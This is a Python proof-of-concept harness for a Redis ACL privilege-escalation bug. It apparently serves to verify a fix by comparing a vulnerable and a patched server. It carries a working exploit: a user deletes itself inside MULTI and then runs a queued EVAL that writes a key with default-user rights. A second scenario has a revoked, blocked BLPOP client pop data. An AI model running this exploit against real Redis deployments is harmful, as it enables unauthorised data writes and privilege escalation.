#!/usr/bin/env python3
"""Redis ACL post-revocation privilege escalation trigger (8.8.5 vs 8.8.6).

The bug: `deauthenticateAndCloseClient()` switches a client whose ACL user was
deleted to `DefaultUser` (`on nopass ~* +@all` on a stock server).  Commands
that client still runs from an in-flight context -- the rest of a MULTI/EXEC
transaction after the transaction itself deletes the user, or a blocked
command woken before the client is freed -- are then checked against the
default user's permissions.  The fix introduces an unlinked permissionless
`(unpriv)` placeholder user instead.

This harness drives an unprivileged user that can only run
`+multi +exec +acl +eval` and has no key patterns and no `+set`.  It cannot
write anything on its own (probe).  After `ACL DELUSER <self>` inside MULTI,
8.8.5 executes the queued `EVAL ... redis.call('SET', ...)` as `default` and
writes an arbitrary key; 8.8.6 rejects it as `(unpriv)` and logs the denial.

Scenario 2 reproduces the blocked-client variant: an admin deletes a user that
is blocked in BLPOP and pushes an element in the same transaction.  8.8.5 lets
the revoked client pop the element as `default`; 8.8.6 leaves it in the list.

Output is key=value lines consumed by verify.sh; no timestamps or paths.
"""

import json
import os
import socket
import sys
import time

HOST_VULN = os.environ.get("REDIS_VULN_HOST", "redis-vuln")
HOST_FIXED = os.environ.get("REDIS_FIXED_HOST", "redis-fixed")
PORT = int(os.environ.get("REDIS_PORT", "6379"))
CONNECT_TIMEOUT = 20.0
IO_TIMEOUT = 10.0

UNPRIV_USER = "(unpriv)"
EVAL_PAYLOAD = "return redis.call('SET','secret','pwned')"


class RespError(Exception):
    """A RESP error reply."""


class Closed(Exception):
    """The peer closed the connection (read returned EOF)."""


class TimedOut(Exception):
    """The peer did not answer within the IO timeout."""


class Conn:
    def __init__(self, host, port=PORT):
        self.host = host
        self.sock = None
        self.buf = b""
        self.sock = socket.create_connection((host, port), timeout=CONNECT_TIMEOUT)
        self.sock.settimeout(IO_TIMEOUT)
        self.sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)

    def close(self):
        try:
            self.sock.close()
        except OSError:
            pass

    def __enter__(self):
        return self

    def __exit__(self, *exc):
        self.close()

    # -- RESP2 encoding ---------------------------------------------------
    def send(self, *args):
        out = [b"*%d\r\n" % len(args)]
        for a in args:
            if isinstance(a, str):
                a = a.encode()
            out.append(b"$%d\r\n%s\r\n" % (len(a), a))
        self.sock.sendall(b"".join(out))

    # -- RESP2 decoding ---------------------------------------------------
    def _fill(self):
        try:
            chunk = self.sock.recv(65536)
        except TimeoutError:
            raise TimedOut("read timeout")
        except (ConnectionResetError, BrokenPipeError):
            raise Closed("connection reset")
        if not chunk:
            raise Closed("eof")
        self.buf += chunk

    def _line(self):
        while b"\r\n" not in self.buf:
            self._fill()
        line, self.buf = self.buf.split(b"\r\n", 1)
        return line

    def _take(self, n):
        while len(self.buf) < n:
            self._fill()
        data, self.buf = self.buf[:n], self.buf[n:]
        return data

    def read(self):
        line = self._line()
        kind, rest = line[:1], line[1:]
        if kind == b"+":
            return rest.decode("utf-8", "replace")
        if kind == b"-":
            raise RespError(rest.decode("utf-8", "replace"))
        if kind == b":":
            return int(rest)
        if kind == b"$":
            n = int(rest)
            if n == -1:
                return None
            return self._take(n + 2)[:-2].decode("utf-8", "replace")
        if kind == b"*":
            n = int(rest)
            if n == -1:
                return None
            return [self.read() for _ in range(n)]
        if kind == b"_":  # RESP3 null, in case HELLO switched the proto
            return None
        if kind == b"#":
            return rest == b"t"
        if kind == b",":
            return float(rest)
        raise ValueError("unexpected RESP type %r" % kind)

    def cmd(self, *args):
        self.send(*args)
        return self.read()

    def cmd_allow_error(self, *args):
        """Return ('ok', value) or ('error', message) instead of raising."""
        try:
            return "ok", self.cmd(*args)
        except RespError as exc:
            return "error", str(exc)


def jsonable(value):
    if isinstance(value, RespError):
        return "!" + str(value)
    if isinstance(value, list):
        return [jsonable(v) for v in value]
    return value


def norm(value):
    """Compact, deterministic rendering of a reply for key=value output."""
    text = json.dumps(jsonable(value), sort_keys=True, separators=(",", ":"))
    return text


def exec_reply(conn):
    """Send EXEC and classify what comes back.

    The client whose user the transaction deletes is closed after the reply, so
    both a well-formed reply and an EOF are normal; a timeout is not.
    """
    try:
        conn.send("EXEC")
        value = conn.read()
        return norm(value)
    except RespError as exc:
        return "error:" + str(exc)
    except Closed:
        return "io-error"
    except TimedOut:
        return "timeout"
    except OSError:
        return "io-error"


def wait_ready(host):
    deadline = time.time() + CONNECT_TIMEOUT
    last = None
    while time.time() < deadline:
        try:
            with Conn(host) as c:
                if c.cmd("PING") == "PONG":
                    return c.cmd("INFO", "server")
        except (OSError, Closed, RespError) as exc:
            last = exc
            time.sleep(0.25)
    raise RuntimeError("target %s not ready: %s" % (host, last))


def server_version(info):
    for line in info.splitlines():
        if line.startswith("redis_version:"):
            return line.split(":", 1)[1].strip()
    return "unknown"


def acl_log(conn, count=10):
    """Return the ACL LOG as a list of dicts (RESP2 flat field/value arrays)."""
    reply = conn.cmd("ACL", "LOG", str(count))
    entries = []
    for item in reply or []:
        if isinstance(item, list):
            entries.append(dict(zip(item[0::2], item[1::2])))
    return entries


def wait_blocked(admin, want=1, seconds=10.0):
    deadline = time.time() + seconds
    seen = 0
    while time.time() < deadline:
        info = admin.cmd("INFO", "clients") or ""
        for line in info.splitlines():
            if line.startswith("blocked_clients:"):
                seen = int(line.split(":", 1)[1])
        if seen >= want:
            return True
        time.sleep(0.05)
    return False


def create_user(admin, name, rules):
    return admin.cmd("ACL", "SETUSER", name, *rules)


def scenario_multi(admin, host, prefix):
    """Self-DELUSER inside MULTI, then a queued EVAL that writes a key."""
    obs = {}

    # A low-privileged user: transaction/ACL/EVAL commands, no key patterns,
    # no +set.  This is the user whose account is revoked mid-stream.
    create_user(
        admin,
        "attacker",
        ["reset", "on", "nopass", "+multi", "+exec", "+acl", "+eval"],
    )

    # Probe: the same user cannot write the key directly.
    probe = Conn(host)
    try:
        obs["probe_auth"] = str(probe.cmd_allow_error("AUTH", "attacker", "")[0])
        kind, msg = probe.cmd_allow_error("SET", "secret", "pwned")
        obs["probe_set"] = "DENIED" if kind == "error" and "NOPERM" in msg else norm(msg)
        kind, msg = probe.cmd_allow_error("EVAL", EVAL_PAYLOAD, "0")
        denied = kind == "error" and ("NOPERM" in msg or "no permissions" in msg)
        obs["probe_eval"] = "DENIED" if denied else norm(msg)
    finally:
        probe.close()

    # Fresh ACL log so only the exploit path is recorded.
    admin.cmd("ACL", "LOG", "RESET")
    admin.cmd("CONFIG", "SET", "acllog-max-len", "10")

    exploit = Conn(host)
    try:
        obs["auth"] = str(exploit.cmd_allow_error("AUTH", "attacker", "")[0])
        obs["multi"] = norm(exploit.cmd("MULTI"))
        obs["queued_deluser"] = norm(exploit.cmd("ACL", "DELUSER", "attacker"))
        obs["queued_eval"] = norm(exploit.cmd("EVAL", EVAL_PAYLOAD, "0"))
        obs["exec_reply"] = exec_reply(exploit)
    finally:
        exploit.close()

    secret = admin.cmd("GET", "secret")
    obs["secret"] = "nil" if secret is None else str(secret)
    log = acl_log(admin)
    obs["acl_log_count"] = str(len(log))
    if log:
        first = log[0]
        obs["acl_log_username"] = str(first.get("username", ""))
        obs["acl_log_object"] = str(first.get("object", ""))
        obs["acl_log_context"] = str(first.get("context", ""))
        obs["acl_log_reason"] = str(first.get("reason", ""))
    else:
        obs["acl_log_username"] = ""
        obs["acl_log_object"] = ""
        obs["acl_log_context"] = ""
        obs["acl_log_reason"] = ""
    obs["attacker_still_exists"] = norm(admin.cmd("ACL", "GETUSER", "attacker") is not None)
    return obs


def scenario_blocked(admin, host, prefix):
    """Delete a BLPOP-blocked user and push in the same EXEC."""
    obs = {}
    admin.cmd("DEL", "mylist")
    create_user(admin, "popper", ["reset", "on", "nopass", "+blpop", "~mylist"])

    blocked = Conn(host)
    try:
        obs["auth"] = str(blocked.cmd_allow_error("AUTH", "popper", "")[0])
        blocked.send("BLPOP", "mylist", "0")
        obs["blocked"] = "yes" if wait_blocked(admin) else "no"

        # The admin deletes the user and wakes its BLPOP in one transaction.
        admin.cmd("MULTI")
        obs["queued_deluser"] = norm(admin.cmd("ACL", "DELUSER", "popper"))
        obs["queued_rpush"] = norm(admin.cmd("RPUSH", "mylist", "a"))
        obs["exec_reply"] = exec_reply(admin)

        # If the revoked client is served, it consumes the element.
        try:
            obs["woken_reply"] = norm(blocked.read())
        except RespError as exc:
            obs["woken_reply"] = "error:" + str(exc)
        except Closed:
            obs["woken_reply"] = "io-error"
        except TimedOut:
            obs["woken_reply"] = "timeout"

        deadline = time.time() + 2.0
        while True:
            obs["list"] = norm(admin.cmd("LRANGE", "mylist", "0", "-1"))
            if obs["list"] == "[]" or time.time() > deadline:
                break
            time.sleep(0.05)
    finally:
        blocked.close()
    return obs


def run(host, label):
    info = wait_ready(host)
    admin = Conn(host)
    try:
        obs = {"server_version": server_version(info)}
        for key, value in scenario_multi(admin, host, label).items():
            obs["multi_" + key] = value
        for key, value in scenario_blocked(admin, host, label).items():
            obs["blocked_" + key] = value
        # Reset the low-privilege users so a rerun starts from the same state.
        admin.cmd_allow_error("ACL", "DELUSER", "attacker")
        admin.cmd_allow_error("ACL", "DELUSER", "popper")
        admin.cmd("DEL", "secret", "mylist")
        return obs
    finally:
        admin.close()


def main():
    failures = []
    for label, host in (("vuln", HOST_VULN), ("fixed", HOST_FIXED)):
        try:
            obs = run(host, label)
        except Exception as exc:  # noqa: BLE001 - report, do not crash the verifier
            print("%s_error=%s" % (label, str(exc).replace("\n", " ")))
            failures.append("%s harness error: %s" % (label, exc))
            continue
        for key, value in obs.items():
            print("%s_%s=%s" % (label, key, value))

    if failures:
        for f in failures:
            print("[-] " + f)
        return 2
    print("[+] trigger completed")
    return 0


if __name__ == "__main__":
    sys.exit(main())
